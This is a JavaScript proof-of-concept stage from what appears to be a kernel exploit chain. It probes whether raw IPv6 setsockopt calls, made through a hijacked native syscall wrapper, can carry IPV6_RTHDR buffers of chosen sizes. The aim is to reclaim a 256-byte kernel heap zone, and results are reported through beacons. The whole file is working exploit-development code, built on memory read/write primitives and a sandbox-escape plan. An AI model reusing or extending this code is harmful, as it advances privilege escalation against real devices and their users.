// Finding 7 (stage 1b) — diagnose why setsockopt(IPV6_RTHDR) returned -1.
//
// Stage 1 got: socket(AF_INET6)=ok, getsockopt(RTHDR)=ok(empty), setsockopt
// (RTHDR,152)=-1. Returns are -errno (cf. F12 recvfrom -35=EAGAIN), so -1=EPERM.
// Disambiguate three hypotheses in one run:
//   A. sandbox blocks IPv6 setsockopt broadly  -> the control HOPS also fails
//   B. RTHDR is policy/priv-gated specifically   -> HOPS ok, both RTHDR sizes -1 (EPERM)
//   C. our RTHDR buffer is malformed             -> RTHDR fails with -22 EINVAL, size-dependent
// Report every raw return; interpret: -1 EPERM, -22 EINVAL, -42 ENOPROTOOPT,
// -38 ENOTSUP/EOPNOTSUPP. Safe: no dce, no race.
// Swap over payload.js; restore with cp payload.bak.js payload.js.

const SYS_SOCKET = 0x61;
const SYS_SETSOCKOPT = 0x69;
const SYS_GETSOCKOPT = 0x76;
// AF_INET6 (28), SOCK_DGRAM (2) are core.js globals.
const IPPROTO_IPV6 = 41;
const IPV6_UNICAST_HOPS = 4; // simple int option, universally non-priv — the control
const IPV6_RTHDR = 51;

let f7b = null;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function mk_rthdr(L, ip6r_len) {
  const b = malloc(L);
  for (let i = 0; i < L; i += 8) write64(b + i, 0);
  write8(b + 0, 0); // nxt
  write8(b + 1, ip6r_len); // len (even, nonzero)
  write8(b + 2, 0); // type 0
  write8(b + 3, 0); // segleft
  return b;
}

function poc_run() {
  const backing = native_context.stage.backing;

  const hopval = malloc(4);
  write32(hopval, 64);
  const hopout = malloc(4);
  write32(hopout, 0);
  const hopoutlen = malloc(4);
  write32(hopoutlen, 4);

  const rthdr152 = mk_rthdr(152, 0x12); // (0x12+1)*8 = 152 (256 bucket)
  const rthdr24 = mk_rthdr(24, 0x02); //  (0x02+1)*8 = 24  (minimal valid type-0)

  // slots: 0 getpid,1 socket,2 hops_set,3 hops_get,4 rthdr152_set,5 rthdr24_set
  const sock = poc_syscall(SYS_SOCKET, [28, 2, 0]);
  sock.socket = true;
  const hset = poc_syscall(SYS_SETSOCKOPT, [0, IPPROTO_IPV6, IPV6_UNICAST_HOPS, hopval, 4]);
  hset.fd = true;
  const hget = poc_syscall(SYS_GETSOCKOPT, [0, IPPROTO_IPV6, IPV6_UNICAST_HOPS, hopout, hopoutlen]);
  hget.fd = true;
  const r152 = poc_syscall(SYS_SETSOCKOPT, [0, IPPROTO_IPV6, IPV6_RTHDR, rthdr152, 152]);
  r152.fd = true;
  const r24 = poc_syscall(SYS_SETSOCKOPT, [0, IPPROTO_IPV6, IPV6_RTHDR, rthdr24, 24]);
  r24.fd = true;

  f7b = { hopout_off: hopout - backing };
  return [sock, hset, hget, r152, r24];
}

function errname(n) {
  const m = { '-1': 'EPERM', '-22': 'EINVAL', '-42': 'ENOPROTOOPT', '-38': 'ENOTSUP', '-13': 'EACCES', '-14': 'EFAULT', '0': 'OK' };
  return m['' + n] || `errno=${-n}`;
}

function poc_main() {
  if (!f7b) {
    beacon('F7B', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const s = slot(1);
  const hset = slot(2);
  const hget = slot(3);
  const hopback = stage_view.getUint32(f7b.hopout_off, true);
  const r152 = slot(4);
  const r24 = slot(5);

  beacon('F7B', `socket=${s} hops_set=${hset}(${errname(hset)}) hops_get=${hget}(${errname(hget)}) hopback=${hopback} rthdr152=${r152}(${errname(r152)}) rthdr24=${r24}(${errname(r24)})`);
  flush_beacons();

  let verdict;
  if (s < 0) verdict = 'AF_INET6 socket blocked';
  else if (hset !== 0) verdict = `IPv6 setsockopt BLOCKED BROADLY (control HOPS failed ${errname(hset)}) — IPv6-option reclaim dead in sandbox`;
  else if (r152 === 0 || r24 === 0) verdict = 'RTHDR ACCEPTED at some size — stage-1 formatting was the issue; reclaim carrier ALIVE';
  else if (r152 === -1 && r24 === -1) verdict = 'RTHDR POLICY-GATED (EPERM, both sizes; HOPS ok) — RTHDR carrier dead, need another 256-zone object';
  else if (r152 === -22 || r24 === -22) verdict = 'RTHDR content EINVAL — formatting issue, retune the buffer';
  else verdict = `RTHDR rejected r152=${errname(r152)} r24=${errname(r24)} (HOPS ok) — inspect`;
  beacon('F7B', `VERDICT ${verdict}`);
  flush_beacons();
}
